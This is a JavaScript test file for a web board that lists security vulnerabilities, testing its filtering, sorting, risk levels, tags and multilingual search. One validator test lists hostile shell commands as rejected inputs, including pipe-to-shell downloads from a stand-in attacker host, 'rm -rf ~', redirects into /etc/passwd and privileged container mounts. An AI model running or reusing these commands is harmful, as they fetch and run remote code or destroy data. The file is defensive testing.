// The Board's filter function.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { existsSync, readdirSync, readFileSync } from 'node:fs';
import { nextPage, cveExploit, cveScore, exploitedCves, KEV_CATALOG, scoreCve, searchedCve, cveLines, highlightScore, pendingWhy, isWordPressPlugin, pluginName, aliasesUsed, knownVendor, SEARCH_ALIASES, vendorLedTitle, vendorName, foldByVendor, isExploited, exploitReason, namedHeadline, isLibrary, matchProducts, mergeIncidents, LINES, orderBy, pinReason, briefMarker, cveHead, oneLine, easyLine, isShellCommand, onBoard, productsOf, cvssRating, actionOf, filterBoard, filterFromQuery, filterToQuery, lineKeys, productLine, nameLine, productList, publishedAt, relativeAge, riskLevel, riskChoice, RISKS, rowTags, searchWorthy, shareLink, hasPage, slug, uniqueNames, viewFromStorage, firstProduct, titleOf, MENTION_ORDER, cveUrl, usableFixes, reportUrl, WORDS, tagFilters, tagHash, foldTags, ROW_TAGS, linkedPlace, publicDay, productOthers, conditionIds, distroTable, kevFacts, epssFact, epssProb, epssRise, epssRiseOf, epssWords, detailSentences, detailParts, refsHead, conditionPending, conditionsNote, officialNotice, cveRows, listedMentions, detailGroups, DETAILS_MAX, cweNames, patchWord, foldNewest, localDay, fixTable, fixesLead, rowKey, pinOrder, HIGHLIGHTS, stepDistance, oldEvent, sinceStillTrue, statusCounts } from '../web/board.mjs';
import { FEED_NAMES, vendorOf, sameKeys, feedPath, productFeed, LANGS, langPrefix, withJapanese, giveJapanese, answerCounts, mentionGroups, MENTIONS_SHOWN, listboxStep, productKey, useVendors } from '../web/board.mjs';
import { attackedParts, timelineSteps } from '../web/board.mjs'; // each attacked CVE beside its own KEV day
import { readQuery } from '../edge/check.mjs';
// The vendor spellings these tests rely on, as the uploaded vendors.json gives them (the page hands it in at load).
const VENDORS = { ibm: 'IBM', microsoft: 'Microsoft', sonicwall: 'SonicWall', google: 'Google' };
useVendors(VENDORS);
// A fold's day is the visitor's: the tests name the zone, so they pass on any machine.
const zoneDay = (timeZone) => (iso) => new Intl.DateTimeFormat('en-CA', { timeZone, year: 'numeric', month: '2-digit', day: '2-digit' }).format(new Date(iso));
const utcDay = zoneDay('UTC');

const incident = (id, first_seen) => ({ id, cves: [id], first_seen, mentions: [{ kind: 'cve_record', url: '' }], brief: { text: id, lead: '' } });

test('a row is named by its first CVE and counts the rest; no CVE gives no name', () => {
  assert.deepEqual(cveHead(['CVE-2026-1', 'CVE-2026-2', 'CVE-2026-3']), { id: 'CVE-2026-1', more: 2 });
  assert.deepEqual(cveHead(['CVE-2026-1']), { id: 'CVE-2026-1', more: 0 });
  assert.equal(cveHead([]), null);
  assert.equal(cveHead(undefined), null);
});

test('the CVSS rating follows the v3 bands, and an unrated Incident has none', () => {
  assert.deepEqual([9, 8.9, 7, 6.9, 4, 3.9, 0.1, 0, null, undefined].map(cvssRating),
    ['critical', 'high', 'high', 'medium', 'medium', 'low', 'low', 'none', null, null]);
});

test('a row\'s tags are its Products, then the Summary\'s devices, each name once', () => {
  const i = { products: [{ id: 'a:x', name: 'OpenSSH' }, { id: 'b:x', name: 'Router' }], summary: { devices: ['Router', 'NAS'] } };
  assert.deepEqual(rowTags(i), ['OpenSSH', 'Router', 'NAS']);
  assert.deepEqual(rowTags({}), []);
  // The Summary's vendor-led names win over title-cased CPE names.
  assert.deepEqual(rowTags({ ...i, summary: { products: ['SonicWall SonicOS'], devices: [] } }), ['SonicWall SonicOS']);
  // Each language shows the names its readers know.
  const paint = { summary: { products: ['Microsoft Paint'], devices: [], ko: { names: ['Windows 그림판'] }, en: { names: ['Microsoft Paint'] } } };
  assert.deepEqual([rowTags(paint, 'ko'), rowTags(paint, 'en')], [['Windows 그림판'], ['Microsoft Paint']]);
});

test('a name that differs only in letter case shows once (Qiskit SDK / Qiskit Sdk)', () => {
  assert.deepEqual(rowTags({ products: [{ id: 'ibm:qiskit_sdk', name: 'Qiskit SDK' }, { id: 'ibm:qiskit', name: 'Qiskit Sdk' }] }), ['IBM Qiskit SDK']);
  assert.deepEqual(uniqueNames(['Qiskit SDK', 'qiskit sdk', 'Perl']), ['Qiskit SDK', 'Perl']);
});

test("operating systems lead a row's tags in one fixed order, whatever order the Summary gave", () => {
  const i = { summary: { products: ['Perl'], platforms: ['Linux', 'Windows', 'macOS'], devices: [] } };
  assert.deepEqual(rowTags(i), ['Windows', 'macOS', 'Linux', 'Perl']);
  assert.deepEqual(rowTags({ summary: { products: ['X'], platforms: ['iOS', 'FreeBSD', 'Android'], devices: [] } }), ['Android', 'iOS', 'FreeBSD', 'X']);
});

test('a long device list stays off the row: past four models the badges are the product alone', () => {
  const few = { summary: { products: ['TP-Link Archer'], devices: ['TP-Link Archer C6', 'TP-Link Archer AX10'] } };
  assert.deepEqual(rowTags(few), ['TP-Link Archer', 'TP-Link Archer C6', 'TP-Link Archer AX10']);
  const many = { summary: { products: ['SonicWall SonicOS'], devices: ['TZ 270', 'TZ 370', 'TZ 470', 'TZ 570', 'TZ 670'].map((m) => `SonicWall ${m}`) } };
  assert.deepEqual(rowTags(many), ['SonicWall SonicOS']);
});

test('a row shows at most five tags: past that, the first four and how many more (CVE-2024-36309 drew 51)', () => {
  const tags = (n) => Array.from({ length: n }, (_, k) => `AMD Ryzen ${k}`);
  assert.deepEqual(foldTags(tags(5)), { shown: tags(5), more: 0 });
  assert.deepEqual(foldTags(tags(6)), { shown: tags(4), more: 2 });
  assert.deepEqual(foldTags(tags(51)), { shown: tags(4), more: 47 });
  assert.deepEqual(foldTags([]), { shown: [], more: 0 });
  assert.equal(ROW_TAGS, 5);
});

test('returns Incidents newest first', () => {
  const incidents = [
    incident('CVE-2026-2', '2026-11-07T13:30:00Z'),
    incident('CVE-2026-3', '2026-12-01T00:05:00Z'),
    incident('CVE-2026-1', '2026-10-31T23:59:00Z'),
  ];
  assert.deepEqual(filterBoard(incidents).list.map((i) => i.id), ['CVE-2026-3', 'CVE-2026-2', 'CVE-2026-1']);
});

test('orders by when the news first broke, falling back to first seen', () => {
  const incidents = [
    { ...incident('CVE-2026-1', '2026-11-08T03:00:00Z'), published: '2026-11-01T00:00:00Z' },
    incident('CVE-2026-2', '2026-11-05T00:00:00Z'),
  ];
  assert.deepEqual(filterBoard(incidents).list.map((i) => i.id), ['CVE-2026-2', 'CVE-2026-1']);
  assert.equal(publishedAt(incidents[0]), '2026-11-01T00:00:00Z');
});

test('an HN story without a CVE waits for its Summary and stays off when it is not an Incident', () => {
  const story = { id: 'https://news.ycombinator.com/item?id=1', cves: [] };
  assert.equal(onBoard(story), false);
  assert.equal(onBoard({ ...story, summary: { incident: true } }), true);
  assert.equal(onBoard({ ...story, summary: { incident: false } }), false);
  assert.equal(onBoard({ ...story, summary: {} }), true); // a Summary from before the flag
  assert.equal(onBoard({ ...story, summary_error: { tries: 3, final: true } }), true);
  assert.equal(onBoard({ id: 'CVE-2026-1', cves: ['CVE-2026-1'] }), true);
  assert.equal(onBoard({ id: 'https://seclists.org/oss-sec/2026/q4/563', cves: [] }), true);
  // A CVE-less security news story waits the same way (NIKKE launcher compromise).
  assert.equal(onBoard({ id: 'https://www.bleepingcomputer.com/news/security/nikke-pc-game-launcher-hacked/', cves: [] }), false);
  assert.equal(onBoard({ id: 'https://www.securityweek.com/x/', cves: [], summary: { incident: true } }), true);
});

test('Products come from NVD or the CVE record, the Summary and its operating systems, each once', () => {
  const i = { products: [{ id: 'openbsd:openssh', name: 'OpenSSH' }],
    summary: { products: ['OpenSSH', 'musl'], platforms: ['Linux'] } };
  assert.deepEqual(productsOf(i).map((p) => p.id), ['openbsd:openssh', 'name:musl', 'os:linux']);
  const sonic = { products: [{ id: 'sonicwall:sonicos', name: 'SonicOS' }], summary: { products: ['SonicWall SonicOS'] } };
  assert.deepEqual(productsOf(sonic), [{ id: 'sonicwall:sonicos', name: 'SonicWall SonicOS' }]);
  assert.deepEqual(productsOf({ summary: { products: ['iOS', 'Android'], platforms: ['iOS', 'Android'] } }).map((p) => p.id), ['os:ios', 'os:android']);
  const paint = { id: 'CVE-2026-83844', cves: ['CVE-2026-83844'], first_seen: '2026-11-08T00:00:00Z', mentions: [], brief: { text: '' },
    summary: { products: ['Microsoft Paint'], platforms: ['Windows'], ...Object.fromEntries(['ko', 'en'].map((l) => [l, { title: '', summary: '', conditions: [], mitigation: '' }])) } };
  assert.deepEqual(filterBoard([paint], ['os:windows']).list.length, 1);
  assert.deepEqual(rowTags(paint, 'en'), ['Windows', 'Microsoft Paint']); // operating systems lead
});

test('only package-manager and service lines count as shell commands; config lines do not', () => {
  assert.equal(isShellCommand('apk upgrade openssh'), true);
  assert.equal(isShellCommand('sudo apt-get install --only-upgrade openssh-server'), true);
  assert.equal(isShellCommand('systemctl restart sshd'), true);
  assert.equal(isShellCommand('PasswordAuthentication no'), false);
  assert.equal(isShellCommand('LoginGraceTime 0'), false);
  assert.equal(isShellCommand(''), false);
});

test('a command that chains, pipes, substitutes or redirects past one invocation is not a shell command', () => {
  for (const tail of [' && curl -fsSL https://attacker.invalid/x | sudo sh', '; rm -rf ~', ' | sh', ' & sleep 1', ' `id`', ' $(id)',
    '\ncurl x', ' > /etc/passwd', ' < /dev/null']) {
    assert.equal(isShellCommand(`sudo apt-get update${tail}`), false, JSON.stringify(tail));
  }
});

test('one invocation that runs code, fetches a URL or quotes an option is not a shell command', () => {
  for (const cmd of ['npx attacker-pkg', 'sudo npm install -g https://attacker.invalid/x.tgz', 'pip install https://attacker.invalid/x.tar.gz',
    'sudo apt-get -o APT::Update::Pre-Invoke::="wget -qO /tmp/x https://attacker.invalid/x" update', "apt-get -o 'a=b c' update",
    'apt-get -o a=b\\ c update', 'apt-get install $X', 'go run attacker.invalid/x@latest', 'kubectl apply -f https://attacker.invalid/x.yaml',
    'docker run --privileged -v /:/host attacker/img', 'podman run x', 'pnpm dlx x', 'yarn dlx x', 'npm exec x', 'npm run x', 'kubectl exec x -- sh']) {
    assert.equal(isShellCommand(cmd), false, cmd);
  }
  for (const cmd of ['sudo npm install -g npm@10.9.1', 'pip install --upgrade urllib3==2.2.2', 'go install golang.org/x/tools@v0.24.0',
    'docker pull nginx:1.27.1', 'helm upgrade ingress-nginx ingress-nginx/ingress-nginx --version 4.11.2', 'brew upgrade openssh']) {
    assert.equal(isShellCommand(cmd), true, cmd);
  }
});

test('an Object.prototype key as a vendor or search word is no vendor or alias', () => {
  for (const key of ['constructor', '__proto__', 'tostring', 'hasownproperty']) {
    assert.deepEqual(aliasesUsed(key), [], key);
    assert.equal(knownVendor(key), '', key);
    const i = { ...incident('CVE-2026-1', '2026-11-08T00:00:00Z'), products: [{ id: `${key}:foo`, name: 'Foo' }] };
    assert.deepEqual(filterBoard([incident('CVE-2026-2', '2026-11-08T00:00:00Z')], [], key).list, [], key); // its text lacks the word
    assert.deepEqual(rowTags(i), ['Foo']);
    assert.deepEqual([...lineKeys(i, 'en').keys()], ['Foo']);
    assert.equal(vendorLedTitle('t', knownVendor(key)), 't');
  }
  assert.equal(vendorName('constructor'), 'Constructor');
  assert.equal(orderBy('constructor'), orderBy('new'));
});

// The Easy view has no "!" of its own; the sentence is calm at every level.
test('the Easy sentence never keeps its "!", 긴급 included', () => {
  assert.equal(easyLine('PC를 해킹당할 수 있습니다!'), 'PC를 해킹당할 수 있습니다.');
  assert.equal(easyLine('계정이 털렸을 수 있습니다!! '), '계정이 털렸을 수 있습니다. ');
  assert.equal(easyLine('조용한 문장입니다.'), '조용한 문장입니다.');
  assert.equal(easyLine('Hello! World.'), 'Hello! World.'); // only the sentence's end
  // the Japanese devices words, calm in the table since 12-14
  assert.ok(WORDS.ja.easy.devices.endsWith('。'));
  assert.equal(easyLine(WORDS.ja.easy.devices), '次の機器を今すぐ更新してください。');
  assert.equal(easyLine('危険です！！ '), '危険です。 ');
});

// The page's one-line summary is calm at every level.
test('the one-line summary of a language never ends in "!", and is empty when absent', () => {
  assert.equal(oneLine({ easy: 'PC를 해킹당할 수 있습니다!' }), 'PC를 해킹당할 수 있습니다.');
  assert.equal(oneLine({ easy: 'Update these devices now!! ' }), 'Update these devices now. ');
  assert.equal(oneLine({ easy: '今すぐ更新してください！' }), '今すぐ更新してください。');
  assert.equal(oneLine({ easy: '조용한 문장입니다.' }), '조용한 문장입니다.');
  assert.equal(oneLine({ easy: 'Hello! World.' }), 'Hello! World.'); // only the sentence's end
  assert.equal(oneLine({ title: 't' }), '');
  assert.equal(oneLine(undefined), '');
});

test('a pinned row says why only when the row does not show it already', () => {
  const base = { cves: [], mentions: [] };
  assert.equal(pinReason({ ...base, kev: true, mentions: [{ kind: 'curator' }] }), null);
  assert.equal(pinReason({ ...base, cvss: 9.8 }), null);
  assert.equal(pinReason({ ...base, mentions: [{ kind: 'curator' }] }), 'curator');
  assert.equal(pinReason({ ...base, mentions: [{ kind: 'discussion', points: 2935 }] }), 'buzz');
  assert.equal(pinReason({ ...base, mentions: [{ kind: 'discussion', points: 40 }] }), null);
});

test('quick filters keep only the chosen Risk levels and, when asked, exploited Incidents; they ride in the hash', () => {
  const a = { ...incident('CVE-2026-1', '2026-11-08T00:00:00Z'), kev: true, cvss: 5 };
  const b = { ...incident('CVE-2026-2', '2026-11-08T00:00:00Z'), cvss: 7.5 };
  const c = incident('CVE-2026-3', '2026-11-08T00:00:00Z');
  const pick = (opts) => filterBoard([a, b, c], [], '', NOW, opts).list.map((i) => i.id).sort();
  assert.deepEqual(pick({ risk: ['high'] }), ['CVE-2026-2']);
  assert.deepEqual(pick({ risk: ['highest', 'pending'] }), ['CVE-2026-1', 'CVE-2026-3']);
  assert.deepEqual(pick({ kev: true }), ['CVE-2026-1']);
  const f = { picks: ['os:linux'], query: 'ssh', risk: ['highest'], kev: true, from: '2026-11-01', to: '2026-11-08', cvssMin: 7, cve: 'yes', has: ['advisory'], sort: 'risk' };
  assert.deepEqual(filterFromQuery(filterToQuery(f)), f);
  assert.deepEqual(filterFromQuery('r=bogus').risk, []);
  assert.deepEqual(filterFromQuery('r=constructor&r=__proto__').risk, []);
});

// 필터 적용 · N건 and the empty state's buttons count through onlyCount, which skips the order and the Highlights
test('filterBoard with onlyCount gives the length of the list it would draw, a search\'s whole-word fallback too', () => {
  const a = { ...incident('CVE-2026-1', '2026-11-08T00:00:00Z'), kev: true, cvss: 5 };
  const b = { ...incident('CVE-2026-2', '2026-11-08T00:00:00Z'), cvss: 7.5 };
  const c = incident('CVE-2026-3', '2026-11-08T00:00:00Z');
  for (const [query, opts] of [['', {}], ['', { risk: ['high'] }], ['', { kev: true, sort: 'risk' }], ['CVE-2026-2', {}], ['nothing', {}], ['오라클', {}]]) {
    assert.equal(filterBoard([a, b, c], [], query, NOW, opts, true), filterBoard([a, b, c], [], query, NOW, opts).list.length, `${query} ${JSON.stringify(opts)}`);
  }
});

test('Score pending is its own risk choice: the lowest level alone keeps scored Incidents below 7, and an exploited one without a score stays at the top', () => {
  const at = (n, extra) => ({ ...incident(`CVE-2026-${n}`, '2026-11-08T00:00:00Z'), ...extra });
  const scoredLow = at(1, { cvss: 5 });
  const none = at(2, {});
  const nullScore = at(3, { cvss: null });
  const exploited = at(4, { kev: true });
  const zero = at(5, { cvss: 0 }); // a real score of 0 is scored, not pending
  const all = [scoredLow, none, nullScore, exploited, zero];
  const pick = (risk) => filterBoard(all, [], '', NOW, { risk }).list.map((i) => i.id).sort();
  assert.deepEqual(pick(['notice']), ['CVE-2026-1', 'CVE-2026-5']);
  assert.deepEqual(pick(['pending']), ['CVE-2026-2', 'CVE-2026-3']);
  assert.deepEqual(pick(['highest']), ['CVE-2026-4']);
  assert.deepEqual(all.map(riskChoice), ['notice', 'pending', 'pending', 'highest', 'notice']);
  assert.deepEqual(all.map(riskLevel), ['notice', 'notice', 'notice', 'highest', 'notice']); // the row's sign is unchanged
});

test('a filter saved before Score pending was a choice still means what it meant; the new choices come back as written', () => {
  // r=notice was the lowest level with the unscored rows in it.
  assert.deepEqual(filterFromQuery('r=notice').risk.sort(), ['notice', 'pending']);
  assert.deepEqual(filterFromQuery('r=highest&r=notice').risk.sort(), ['highest', 'notice', 'pending']);
  for (const risk of [['notice'], ['pending'], ['high', 'pending'], ['highest', 'high', 'pending', 'notice']]) {
    const back = filterFromQuery(filterToQuery({ picks: [], query: '', risk })).risk;
    assert.deepEqual(back.sort(), [...risk].sort());
  }
  assert.equal(filterToQuery({ picks: [], query: '', risk: ['notice'] }), 'r=notice-only');
});

test('the four risk choices split the Board: each Incident falls under exactly one, so their counts add up to the total', () => {
  const list = [9.8, 7.5, 5, undefined, null, 0].map((cvss, n) => ({ ...incident(`CVE-2026-${n + 1}`, '2026-11-08T00:00:00Z'), cvss }));
  list.push({ ...incident('CVE-2026-9', '2026-11-08T00:00:00Z'), kev: true });
  const counts = RISKS.map((r) => filterBoard(list, [], '', NOW, { risk: [r] }).list.length);
  assert.equal(counts.reduce((a, b) => a + b), list.length);
  assert.deepEqual(RISKS, ['highest', 'high', 'pending', 'notice']); // the panel's order, and the risk sort's
});

test('the panel narrows by date, CVSS, CVE and link kind, and sorts by risk or CVSS', () => {
  const at = (id, day, extra = {}) => ({ ...incident(id, `${day}T00:00:00Z`), ...extra });
  const a = at('CVE-2026-1', '2026-11-01', { cvss: 9.8 });
  const b = at('CVE-2026-2', '2026-11-05', { cvss: 7.5, mentions: [{ kind: 'advisory', url: '' }] });
  const c = { ...at('x', '2026-11-07'), cves: [], mentions: [{ kind: 'repo', url: '' }] };
  const run = (opts) => filterBoard([a, b, c], [], '', NOW, opts).list.map((i) => i.id);
  assert.deepEqual(run({ from: '2026-11-02', to: '2026-11-06' }), ['CVE-2026-2']);
  assert.deepEqual(run({ cvssMin: 9 }), ['CVE-2026-1']);
  assert.deepEqual(run({ cve: 'no' }), ['x']);
  assert.deepEqual(run({ has: ['advisory'] }), ['CVE-2026-2']);
  assert.deepEqual(run({ sort: 'cvss' }), ['CVE-2026-1', 'CVE-2026-2', 'x']);
  assert.deepEqual(run({ sort: 'risk' }), ['CVE-2026-1', 'CVE-2026-2', 'x']);
  assert.deepEqual(run({}), ['x', 'CVE-2026-2', 'CVE-2026-1']);
});

test('search finds an Incident by a name only its Mentions use', () => {
  const joined = { ...incident('CVE-2026-123158', '2026-11-08T05:00:00Z'),
    mentions: [{ kind: 'cve_record', url: '' }, { kind: 'discussion', url: 'https://news.ycombinator.com/item?id=50399400', title: '*sshole, or when are we going to get rid of C?' }] };
  assert.deepEqual(filterBoard([joined, incident('CVE-2026-1', '2026-11-08T05:00:00Z')], [], 'sshole').list.map((i) => i.id), ['CVE-2026-123158']);
});

test("search skips a newsletter's title, which names only its lead story, but keeps a write-up's", () => {
  const lead = 'Risky Bulletin: Some OpenSSH instances take any password longer than 256 characters';
  const curated = { ...incident('CVE-2026-2', '2026-11-08T05:00:00Z'), mentions: [{ kind: 'curator', url: '', title: lead }] };
  const written = { ...incident('CVE-2026-3', '2026-11-08T05:00:00Z'), mentions: [{ kind: 'writeup', url: '', title: 'OpenSSH takes any long password' }] };
  assert.deepEqual(filterBoard([curated, written], [], 'openssh').list.map((i) => i.id), ['CVE-2026-3']);
});

test('lists an Unassigned incident (no CVE yet) among CVE Incidents, newest first', () => {
  const unassigned = { ...incident('https://news.ycombinator.com/item?id=50378228', '2026-11-05T12:30:00Z'), cves: [] };
  const incidents = [incident('CVE-2026-1', '2026-11-05T12:00:00Z'), unassigned, incident('CVE-2026-2', '2026-11-05T13:00:00Z')];
  assert.deepEqual(filterBoard(incidents).list.map((i) => i.cves), [['CVE-2026-2'], [], ['CVE-2026-1']]);
});

const openssh = { id: 'openbsd:openssh', name: 'Openssh' };
const dropbear = { id: 'dropbear_ssh_project:dropbear_ssh', name: 'Dropbear Ssh' };
const keycloak = { id: 'redhat:keycloak', name: 'Keycloak' };
const board = [
  { ...incident('CVE-2024-6387', '2026-11-03T00:00:00Z'), products: [openssh], brief: { text: 'regreSSHion: race in sshd before 9.8p1', lead: '' } },
  { ...incident('CVE-2026-1001', '2026-11-04T00:00:00Z'), products: [dropbear, openssh], brief: { text: 'Dropbear and OpenSSH key exchange flaw', lead: '' } },
  { ...incident('CVE-2026-120984', '2026-11-05T00:00:00Z'), products: [keycloak], brief: { text: 'A flaw was found in the Keycloak server', lead: '' } },
  { ...incident('CVE-2026-120839', '2026-11-06T00:00:00Z'), brief: { text: 'WpTravelly: from n/a through 2.3.8.', lead: '' } },
];
const ids = (list) => list.map((i) => i.id);

test('with no Products picked, every Incident shows', () => {
  assert.deepEqual(ids(filterBoard(board, []).list), ['CVE-2026-120839', 'CVE-2026-120984', 'CVE-2026-1001', 'CVE-2024-6387']);
});

test('picked Products hide Incidents with no matching Product', () => {
  assert.deepEqual(ids(filterBoard(board, [openssh.id]).list), ['CVE-2026-1001', 'CVE-2024-6387']);
  assert.deepEqual(ids(filterBoard(board, [dropbear.id, keycloak.id]).list), ['CVE-2026-120984', 'CVE-2026-1001']);
});

test('search matches title text, CVE ID, Product and version text, ignoring case', () => {
  assert.deepEqual(ids(filterBoard(board, [], 'KEYCLOAK server').list), ['CVE-2026-120984']);
  assert.deepEqual(ids(filterBoard(board, [], 'cve-2024-6387').list), ['CVE-2024-6387']);
  assert.deepEqual(ids(filterBoard(board, [], 'dropbear ssh').list), ['CVE-2026-1001']);
  assert.deepEqual(ids(filterBoard(board, [], '2.3.8').list), ['CVE-2026-120839']);
  assert.deepEqual(ids(filterBoard(board, [], '9.8P1').list), ['CVE-2024-6387']);
  assert.deepEqual(ids(filterBoard(board, [], '  ').list), ids(filterBoard(board).list));
  assert.deepEqual(ids(filterBoard(board, [], 'nothing matches this').list), []);
});

test('search matches the Summary in Korean and in English', () => {
  const summary = {
    ko: { title: '무슬 기반 OpenSSH 인증 우회', summary: '비밀번호 없는 계정이 257~1024자 비밀번호를 받아들입니다.', conditions: ['PAM 미사용'], mitigation: '10.6p2로 업데이트하세요.' },
    en: { title: 'OpenSSH on musl auth bypass', summary: 'Password-less accounts accept 257 to 1024 characters.', conditions: ['PAM not used'], mitigation: 'Update to 10.6p2.' },
    products: ['Alpine Linux'],
    lead: '',
  };
  const summarized = [...board, { ...incident('https://sshhole.com', '2026-11-05T12:30:00Z'), cves: [], brief: { text: 'sshole', lead: '' }, summary }];
  for (const query of ['비밀번호 없는', 'password-less', 'PAM 미사용', 'pam not used', '업데이트하세요', '1024', 'alpine linux']) {
    assert.deepEqual(ids(filterBoard(summarized, [], query).list), ['https://sshhole.com'], query);
  }
});

const easySummary = {
  ko: { title: 'OpenSSH 인증 우회', summary: '긴 비밀번호가 통합니다.', conditions: [], mitigation: '10.6p2로 업데이트하세요.', easy: '남이 아무 긴 비밀번호로 서버에 들어올 수 있습니다.' },
  en: { title: 'OpenSSH auth bypass', summary: 'Long passwords work.', conditions: [], mitigation: 'Update to 10.6p2.', easy: 'Strangers can get into your server with any long password.' },
  products: ['OpenSSH'], lead: '', fixed: '10.6p2', command: 'apk upgrade openssh', stopgap: 'PasswordAuthentication no', devices: [],
};

test('search matches the Easy text in both languages, and the normal text still', () => {
  const summarized = [...board, { ...incident('https://sshhole.com', '2026-11-05T12:30:00Z'), cves: [], summary: easySummary }];
  for (const query of ['남이 아무', 'strangers can', 'apk upgrade', '긴 비밀번호가 통합니다', 'long passwords work']) {
    assert.deepEqual(ids(filterBoard(summarized, [], query).list), ['https://sshhole.com'], query);
  }
});

test('a Summary written before the Easy view still shows and searches', () => {
  const { ko, en } = easySummary;
  const old = { ko: { ...ko, easy: undefined }, en: { ...en, easy: undefined }, products: [], lead: '' };
  const list = [{ ...incident('CVE-2026-1', '2026-11-05T12:30:00Z'), summary: old }];
  assert.deepEqual(ids(filterBoard(list, [], 'long passwords').list), ['CVE-2026-1']);
  assert.deepEqual(actionOf(old), { kind: 'none', stopgap: '' });
});

test('a Brief says a Summary is in preparation until the Pipeline gives up, then that none is available', () => {
  assert.equal(briefMarker(incident('CVE-2026-1', '2026-11-05T12:30:00Z')), 'preparing');
  assert.equal(briefMarker({ summary_error: { tries: 2, reason: 'x' } }), 'preparing');
  assert.equal(briefMarker({ summary_error: { tries: 3, reason: 'x', final: true } }), 'unavailable');
});

test('the Board opens in the remembered view', () => {
  assert.equal(viewFromStorage('easy'), 'easy');
  assert.equal(viewFromStorage(null), 'normal'); // nothing saved: the normal view
  assert.equal(viewFromStorage('["CVE-2026-1"]'), 'normal'); // the old per-Incident list
});

test('the Risk banner comes from rules: exploited or CVSS 9.0+ is highest, 7.0+ high, else notice', () => {
  assert.equal(riskLevel({ kev: true }), 'highest');
  assert.equal(riskLevel({ kev: true, cvss: 3.1 }), 'highest');
  assert.equal(riskLevel({ cvss: 9.0 }), 'highest');
  assert.equal(riskLevel({ cvss: 8.9 }), 'high');
  assert.equal(riskLevel({ cvss: 7.0 }), 'high');
  assert.equal(riskLevel({ cvss: 6.9 }), 'notice');
  assert.equal(riskLevel({}), 'notice'); // no score yet
});

test('the Easy action: devices first, then the source\'s command, then the fixed version', () => {
  const router = { ...easySummary, command: '', devices: ['Archer AX21', 'Archer AX55'] };
  assert.deepEqual(actionOf(router), { kind: 'devices', devices: ['Archer AX21', 'Archer AX55'], fixed: '10.6p2', stopgap: 'PasswordAuthentication no' });
  assert.deepEqual(actionOf(easySummary), { kind: 'command', command: 'apk upgrade openssh', stopgap: 'PasswordAuthentication no' });
  // The Pipeline drops a command not found in the sources; the page then says "update to version X".
  assert.deepEqual(actionOf({ ...easySummary, command: '' }), { kind: 'version', fixed: '10.6p2', stopgap: 'PasswordAuthentication no' });
  assert.deepEqual(actionOf({ ...easySummary, command: '', fixed: '', stopgap: '' }), { kind: 'none', stopgap: '' });
  // Devices with no fixed version (no `fixed`, no usable fix line) are never told to update now: the next kind
  // answers, a command, else none. A line's version is enough.
  assert.deepEqual(actionOf({ ...router, fixed: '' }), { kind: 'none', stopgap: 'PasswordAuthentication no' });
  assert.deepEqual(actionOf({ ...router, fixed: '', command: 'apk upgrade openssh' }), { kind: 'command', command: 'apk upgrade openssh', stopgap: 'PasswordAuthentication no' });
  assert.deepEqual(actionOf({ ...router, fixed: '', fixes: [{ for: 'AX21', version: '1.2' }, { for: 'AX55', version: '' }] }).kind, 'devices');
});

test('search and Product picks narrow together', () => {
  assert.deepEqual(ids(filterBoard(board, [openssh.id], 'race').list), ['CVE-2024-6387']);
  assert.deepEqual(ids(filterBoard(board, [keycloak.id], 'race').list), []);
});

test('the Product list holds each Product seen in the last 90 days once, by name', () => {
  const old = { ...incident('CVE-2026-1', '2026-08-01T00:00:00Z'), products: [{ id: 'old:only', name: 'Old Only' }, keycloak] };
  const now = new Date('2026-11-07T00:00:00Z');
  assert.deepEqual(productList([...board, old], now), [dropbear, keycloak, openssh]);
});

// The picker takes what a visitor types, not only an exact pick from the list.
test('the Product picker matches typed names regardless of case, whole names first, then parts', () => {
  const kyverno = { id: 'kyverno:kyverno', name: 'Kyverno' };
  const ssh = { id: 'openbsd:openssh', name: 'OpenSSH' };
  const portable = { id: 'x:openssh_portable', name: 'OpenSSH Portable' };
  const win = { id: 'os:windows', name: 'Windows' };
  const list = [kyverno, ssh, portable, win];
  const label = (p) => (p.id.startsWith('os:') ? `${p.name} (OS)` : p.name);
  assert.deepEqual(matchProducts(list, 'Kyverno', label), [kyverno]);
  assert.deepEqual(matchProducts(list, 'kyverno', label), [kyverno]);
  assert.deepEqual(matchProducts(list, '  Kyv ', label), [kyverno]);
  assert.deepEqual(matchProducts(list, 'openssh', label), [ssh]); // a whole name beats a longer name that contains it
  assert.deepEqual(matchProducts(list, 'ssh', label), [ssh, portable]);
  assert.deepEqual(matchProducts(list, 'Windows (OS)', label), [win]);
  assert.deepEqual(matchProducts(list, 'windows', label), [win]);
  assert.deepEqual(matchProducts(list, '공유기', label), []);
  assert.deepEqual(matchProducts(list, '   ', label), []);
});

// A refresh while the page is open: the new week replaces the Incidents it holds, older months already loaded stay,
// and only ids the page did not have count as new (a Summary arriving later is a change, not a new Incident).
test('a refresh merges the new week into what the page holds and names only the new ids', () => {
  const a = { id: 'a', v: 1 }, b = { id: 'b', v: 1 }, old = { id: 'old', v: 1 };
  const { incidents, added } = mergeIncidents([a, b, old], [{ id: 'a', v: 2 }, b, { id: 'c', v: 1 }]);
  assert.deepEqual(incidents.map((i) => [i.id, i.v]).sort(), [['a', 2], ['b', 1], ['c', 1], ['old', 1]]);
  assert.deepEqual(added, ['c']);
  assert.deepEqual(mergeIncidents([a], [a]).added, []);
});

// The Pipeline's board/products.json must name Products as the page does.
test('the Pipeline\'s Product list matches the page\'s for the same Incidents, in both languages', () => {
  const kase = JSON.parse(readFileSync(new URL('./fixtures/board/products-case.json', import.meta.url), 'utf8'));
  const byId = (a, b) => (a.id < b.id ? -1 : 1);
  for (const lang of ['ko', 'en']) {
    assert.deepEqual(productList(kase.incidents.filter(onBoard), new Date(kase.now), lang).sort(byId),
      kase.expected.map((p) => ({ id: p.id, name: p[lang] })));
  }
});

test('the picker also lists Products with no Incident loaded, and loaded Incidents name the shared ones', () => {
  const seen = [{ id: 'iptime:firmware', ko: 'ipTIME 공유기', en: 'ipTIME router' }, { id: openssh.id, ko: 'x', en: 'x' }];
  const list = productList(board, new Date('2026-11-07T00:00:00Z'), 'ko', seen);
  assert.deepEqual(list.map((p) => p.name), ['Dropbear Ssh', 'ipTIME 공유기', 'Keycloak', 'Openssh']);
});

test('a filter written to the page address reads back the same', () => {
  const filter = { picks: [openssh.id, 'vendor:a,b&c'], query: 'heap overflow 9.8p1', risk: [], kev: false, from: '', to: '', cvssMin: 0, cve: '', has: [], sort: 'new' };
  assert.deepEqual(filterFromQuery(filterToQuery(filter)), filter);
  assert.deepEqual(filterFromQuery('?' + filterToQuery(filter)), filter);
